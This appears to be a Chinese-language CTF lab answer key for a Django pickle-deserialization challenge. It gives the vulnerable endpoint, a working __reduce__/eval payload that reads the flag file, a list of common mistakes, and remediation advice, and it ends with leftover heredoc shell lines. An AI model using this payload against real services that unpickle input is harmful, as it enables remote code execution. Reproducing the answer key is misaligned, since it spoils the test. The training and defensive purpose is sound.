# deserialize-python-django 反序列化（Python / Django）

> 已按 `challenges/deserialize-python-django/README.md` 校准。入口：`POST /api/preferences/import`，JSON 字段 `export` 为 Base64 字符串；flag 在容器 `/app/flag`。

- 漏洞点：导入接口把用户提交的 Base64 解码后直接 `pickle.loads`（无签名/类型校验），返回值会直接回显（响应含 `resultType` / `result` / `applied`）。
- 预期解法：本地用 Python 3 构造恶意对象并 Base64：
  ```python
  import base64, pickle
  class FlagReader:
      def __reduce__(self):
          return (eval, ("open('/app/flag', encoding='utf-8').read()",))
  print(base64.b64encode(pickle.dumps(FlagReader(), protocol=4)).decode())
  ```
  把输出粘贴到导入接口的 `export` 字段提交，响应 `result` 即 flag（`resultType:"str"`，`applied:false` 属正常）。
- 常见错误：
  1. 提交了 JSON 字符串或普通文本而不是 Base64；Base64 有换行/`+` `/` 要保证 JSON 里完整；
  2. `__reduce__` 返回的命令没有回显 → `pickle.loads` 的返回值会作为 `result` 回显，直接用 `eval("open(...).read()")` 即可，不用 `os.system`；
  3. 路径写错 → 本场景 flag 在 `/app/flag`（不是 `/flag`）；
  4. 协议版本问题：`protocol=4` 可用，服务端自身导出为 protocol 5。
- 分级提示要点：L1 数据在服务端会被还原成对象，想想可自动触发的魔法方法；L2 指向 `__reduce__` 与 Base64；L3 总结。
- 修复建议：禁止对不可信数据用 `pickle.loads` / `yaml.load`；改 JSON + Schema 校验；必须签名/HMAC 保护；代码评审规则禁止 `pickle.loads` 接收外部数据。EOF
cat > file-upload-python-django.md <<'EOF'
